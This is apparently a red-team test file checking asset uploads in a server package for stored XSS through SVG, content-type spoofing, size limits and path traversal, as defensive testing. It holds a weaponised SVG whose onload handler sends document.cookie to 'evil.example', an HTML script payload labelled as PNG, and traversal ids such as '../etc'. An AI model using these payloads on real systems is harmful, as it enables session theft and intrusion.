/**
 * ADVERSARY A2 — Asset upload / serve attacks against packages/server/src/assets.ts + index.ts
 *
 * Oracle clauses:
 *  - ARCHITECTURE.md §IP/data-sovereignty: "MinIO/local assets … zero third-party egress";
 *    assets.ts header: "NEVER a public cloud bucket/CDN", "Uploads are validated
 *    (type allow-list + size cap) before writing."
 *  - assets.ts admits open holes in a TODO: "re-validate magic bytes match contentType;
 *    for SVG, sanitize to strip scripts."
 *
 * These tests encode the SECURE expectation and therefore FAIL against the current scaffold,
 * exposing the defect. They do NOT fix anything.
 *
 * Run: cd packages/server && npx vitest run src/__tests__/adversary/asset_security.test.ts
 */
import { describe, it, expect, afterAll } from 'vitest';
import { FsAssetStore } from '../../assets.js';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const root = mkdtempSync(join(tmpdir(), 'wb-a2-assets-'));
const store = new FsAssetStore(root);
afterAll(() => { try { rmSync(root, { recursive: true, force: true }); } catch {} });

// A weaponised SVG: both an inline <script> and an onload handler that beacons the
// document cookie to an off-host attacker — i.e. an egress + stored-XSS primitive.
const SVG_XSS = Buffer.from(
  `<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10" ` +
  `onload="fetch('http://evil.example/exfil?c='+document.cookie)">` +
  `<script>alert(document.domain)</script>` +
  `<rect width="10" height="10"/></svg>`,
  'utf8',
);

describe('A2 · asset upload / serve', () => {
  // ─── FINDING AS-1 · P1 · Stored XSS via unsanitised SVG ───────────────────────
  // Clause: assets.ts allow-list includes 'image/svg+xml'; TODO concedes SVG is not
  // sanitised. index.ts GET serves bytes back with that exact Content-Type and NO
  // Content-Disposition / X-Content-Type-Options. Opening the asset URL top-level
  // executes the script in the app's origin → session/board theft + off-host egress.
  it('[P1][AS-1] SVG is served back unsanitised (stored XSS + egress primitive)', async () => {
    await store.put('board1', 'logo', SVG_XSS, 'image/svg+xml');
    const got = await store.get('board1', 'logo');
    expect(got).not.toBeNull();
    const text = got!.bytes.toString('utf8');
    // SECURE EXPECTATION: active content stripped before it can ever be served.
    expect(/<script|onload=|onerror=|javascript:/i.test(text)).toBe(false);
  });

  // ─── FINDING AS-2 · P1 · Content-type spoofing (no magic-byte validation) ─────
  // Clause: "Uploads are validated (type allow-list + size cap) before writing" but
  // the declared Content-Type is attacker-controlled (set verbatim from the request
  // header in index.ts) and never checked against the actual bytes. An attacker can
  // store arbitrary active content under an "image/*" label; GET echoes the label.
  it('[P1][AS-2] accepts bytes whose signature contradicts the declared type', async () => {
    const htmlBytes = Buffer.from('<!doctype html><script>alert(1)</script>', 'utf8');
    // SECURE EXPECTATION: a declared image/png with non-PNG magic bytes is rejected.
    await expect(store.put('board1', 'spoof', htmlBytes, 'image/png')).rejects.toThrow();
  });

  // ─── FINDING AS-3 · P2 · No defence-in-depth content-type on unknown types ────
  // Clause (on-host IP): a stored octet-stream is served with its stored type and the
  // GET handler sets no X-Content-Type-Options: nosniff, so browser MIME-sniffing can
  // reinterpret an "image" as HTML. This test documents that GET lacks nosniff by
  // asserting the serve path never emits the header (static check in index_static.test.ts).
  // (behavioural placeholder — see index_static.test.ts AS-3 for the source-level assertion)

  // ─── SANITY · the size cap itself works at the store layer ────────────────────
  // (the real oversize defect is the UNBOUNDED pre-buffer in index.ts — see
  //  index_static.test.ts AS-4. This confirms the store cap exists so the report is fair.)
  it('[sanity] FsAssetStore rejects > 20MB at the store layer', async () => {
    const big = Buffer.alloc(20 * 1024 * 1024 + 1);
    await expect(store.put('board1', 'big', big, 'image/png')).rejects.toThrow(/too large/i);
  });

  // ─── PATH TRAVERSAL · confirmed DEFENDED (negative result, kept as regression) ─
  // Clause: "assetId must be a safe slug — never let it escape the board dir".
  // The SAFE slug regex + startsWith guard block ../, encoded dots, and slashes.
  // Red-team conclusion: traversal in boardId/assetId is NOT exploitable at the
  // store layer. These assertions PASS and guard against future regressions.
  it('[regression] rejects path-traversal ids in boardId and assetId', async () => {
    await expect(store.put('../etc', 'x', Buffer.from('x'), 'image/png')).rejects.toThrow();
    await expect(store.put('b', '../../secret', Buffer.from('x'), 'image/png')).rejects.toThrow();
    await expect(store.put('b', '..', Buffer.from('x'), 'image/png')).rejects.toThrow();
    await expect(store.put('b', 'a/b', Buffer.from('x'), 'image/png')).rejects.toThrow();
  });
});
